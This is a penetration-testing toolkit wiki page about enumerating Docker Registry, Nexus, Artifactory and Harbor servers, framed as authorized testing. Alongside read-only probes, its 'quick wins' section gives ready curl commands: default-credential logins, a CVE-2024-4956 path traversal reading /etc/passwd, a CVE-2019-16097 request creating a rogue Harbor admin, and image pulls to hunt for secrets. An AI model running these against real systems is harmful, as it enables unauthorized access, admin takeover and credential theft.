---
service: artifact
title: Artifact / Package / Container Registries
ports: 5000, 443, 8081, 8082, 8443, 9443
aliases: docker-registry, nexus, artifactory, harbor
---

# Artifact registries — quick wins

**When you see it:** a Docker Registry v2 presence probe, Nexus status/banner, Artifactory
version, or Harbor system-info endpoint answering unauthenticated — registries hold build
artifacts, container images, and CI credentials, and default admin creds are common.
`enum-artifact.sh` probes `/v2/` **presence** (not `_catalog`), Nexus status + `Server:`
banner, Artifactory `/api/system/version`, and Harbor `/api/v2.0/systeminfo` — all read-only,
no pulls, no writes. Ports 443/8443/9443 are treated as HTTPS-only; everything else is tried
with both schemes.

> Authorized testing only. Triage is read-only; steps marked ✏️ pull/download or write to
> the registry — get sign-off before pulling images or pushing layers.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-artifact.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-artifact.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5000, 443, 8081, 8082, 8443, 9443`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Artifact and registry endpoint detection
- **2 / enumeration** — Read-side repository/catalog checks

### Risk & scope

- Tags: `artifact`, `registry`, `supply-chain`.
- Priority base: `845`.
- Next action: Review anonymous package/image metadata and writable repository risk

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Docker Registry v2: "present" = HTTP 200 **and** Docker-Distribution-API-Version
# response header. Status alone is not enough; a 200 on /v2/ without that header
# is a reverse proxy, not a registry.
curl -skI https://H:5000/v2/ | grep -i 'docker-distribution-api-version'
# If the registry is present, THEN ask for the catalog (dispatcher never does):
curl -sk https://H:5000/v2/_catalog
# Nexus 3.x: /status returns JSON on older builds, HTTP 200 **empty body** on 3.99.2+.
# Always inspect the response headers too — Nexus emits `Server: Nexus/<version>`
# on every response regardless of auth or endpoint, so the banner is the
# version-of-record when the body is empty.
curl -skD - http://H:8081/service/rest/v1/status -o /dev/null | grep -i '^Server:'
# Artifactory / Harbor version endpoints:
curl -sk http://H:8081/artifactory/api/system/version
curl -sk https://H/api/v2.0/systeminfo
```

## Quick wins

### Docker Registry v2 — unauth catalog → image pull ✏️
```sh
curl -sk https://H:5000/v2/_catalog
curl -sk https://H:5000/v2/REPO/tags/list
# Per-repo: confirm a tag is pullable before launching docker pull on a heavy image.
curl -sk https://H:5000/v2/REPO/manifests/TAG
# pull + inspect a layer for secrets:
docker pull H:5000/REPO:TAG && docker save H:5000/REPO:TAG -o img.tar
```
*Why:* an anonymous `_catalog` **reveals repository names**; it does NOT by itself prove
pull authorisation — catalog, tag, manifest, and blob permissions can be scoped
independently per repo. Verify tag and manifest reachability per repository before
assuming every image is pullable. Layers routinely embed `.env`, cloud tokens, and source;
`push` capability = supply-chain compromise.

### Nexus — recover version before you pick a CVE ✏️
```sh
# 1. If /service/rest/v1/status returned empty 200, read the banner:
grep -i '^Server:' "$OUT/<ip>/nexus_<scheme>_<port>.headers"
# → Server: Nexus/3.99.2-01 (COMMUNITY)
# 2. Compare that version against CVE-2024-4956 (unauth file read, Nexus 3.x < 3.68.1)
#    and CVE-2019-7238 (unauth RCE, Nexus 3 < 3.15).
curl -sk -u admin:admin123 http://H:8081/service/rest/v1/status/check
# 3. Only if the version is in range:
curl -sk "http://H:8081/%2F%2F%2F%2F%2F%2F..%2f..%2f..%2f..%2fetc%2fpasswd"   # CVE-2024-4956
```
*Why:* Nexus 3.99.2 returns HTTP 200 with an empty body on `/status`, so the status call alone
tells you nothing about which CVEs are in scope. The dispatcher's banner fallback already
captured the version — read `nexus_<scheme>_<port>.headers` **before** firing default-cred checks
or launching CVE-2024-4956, or you'll burn noise on a patched 3.68.x+ install. `admin:admin123`
is the shipped Nexus default; CVE-2024-4956 is unauth arbitrary file read; CVE-2019-7238
(Nexus 3 < 3.15) is unauth RCE via the components API.

### Artifactory default admin ✏️
```sh
curl -sk -u admin:password http://H:8081/artifactory/api/system/ping
```
*Why:* `admin:password` is the JFrog default; authenticated access exposes every repo,
build info, and often deploy tokens reusable across the pipeline.

### Harbor unauth admin-creation — CVE-2019-16097 ✏️
```sh
curl -sk -XPOST -H "Content-Type: application/json" https://H/api/users \
  -d '{"username":"pwn","email":"a@a.io","password":"Passw0rd!","realname":"x","has_admin_role":true}'
```
*Why:* Harbor < 1.7.6 / 1.8.3 ignores the `has_admin_role` field on registration → create your
own admin and take the registry.

## aranum helpers
- `aranumtoolkit/network/enum-artifact.sh` — read-only HTTP probes via `curl` only
  (the auto-synced capabilities block lists `docker` and `host` because other
  dispatchers in the same sync source use them; this one shells out to `curl`
  only). For each target the dispatcher writes separate per-probe artifacts under
  `$OUT/$ip/`:
  - `registry_<scheme>_<port>.{headers,body}` — Docker Registry v2 `/v2/` probe.
    Hit **only** when the response carries `Docker-Distribution-API-Version`;
    "UNAUTH catalog surface" is inferred from a 200 on `/v2/` and does not by
    itself establish catalog or repository-pull authorisation.
  - `nexus_<scheme>_<port>.{headers,json}` — Nexus `/service/rest/v1/status`.
    JSON-body hit wins when both `"version"` and `"edition"` are present;
    otherwise the `Server: Nexus/<version>` banner fallback fires (observed on
    Nexus 3.99.2).
  - `artifactory_<scheme>_<port>.{headers,json}` — JFrog `/artifactory/api/system/version`.
  - `harbor_<scheme>_<port>.{headers,json}` — Harbor `/api/v2.0/systeminfo`.
  Scheme selection: `443`, `8443`, and `9443` are HTTPS-only; everything else
  is tried both over `http` and `https`. The dispatcher never pulls, never
  writes, and never attempts the Nexus CVE-2024-4956 traversal — those are
  operator follow-ups.

## Gotchas
- Registry v2 401 means auth is required, but token realms are often misconfigured — check `Www-Authenticate` and try anonymous token issuance.
- Nexus/Artifactory both default to 8081 (and 8082 for Artifactory Docker); fingerprint before assuming which product.
- Harbor sits behind 80/443 with a reverse proxy — API base is `/api/v2.0/` (v2) or `/api/` (legacy v1).
- Pulling large images is loud and slow — target tags likely to hold secrets (`latest`, `builder`, `ci`).

## Sources
- Docker Registry HTTP API v2 spec; CVE-2024-4956 / CVE-2019-7238 (Nexus); CVE-2019-16097 (Harbor);
  HackTricks `5000-pentesting-docker-registry`.

<!-- rev10:capabilities:start -->
<!-- synced from enum-artifact.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`, `docker`, `host`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-artifact.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `sonatype/nexus3:latest`

**Wire-protocol surface:** REAL-DAEMON — Sonatype Nexus Repository OSS from Docker Hub. Full Java-stack real daemon, the dispatcher reads real Server/X-Nexus-* headers and the real /service/rest/v1/status endpoint.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `25.75s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

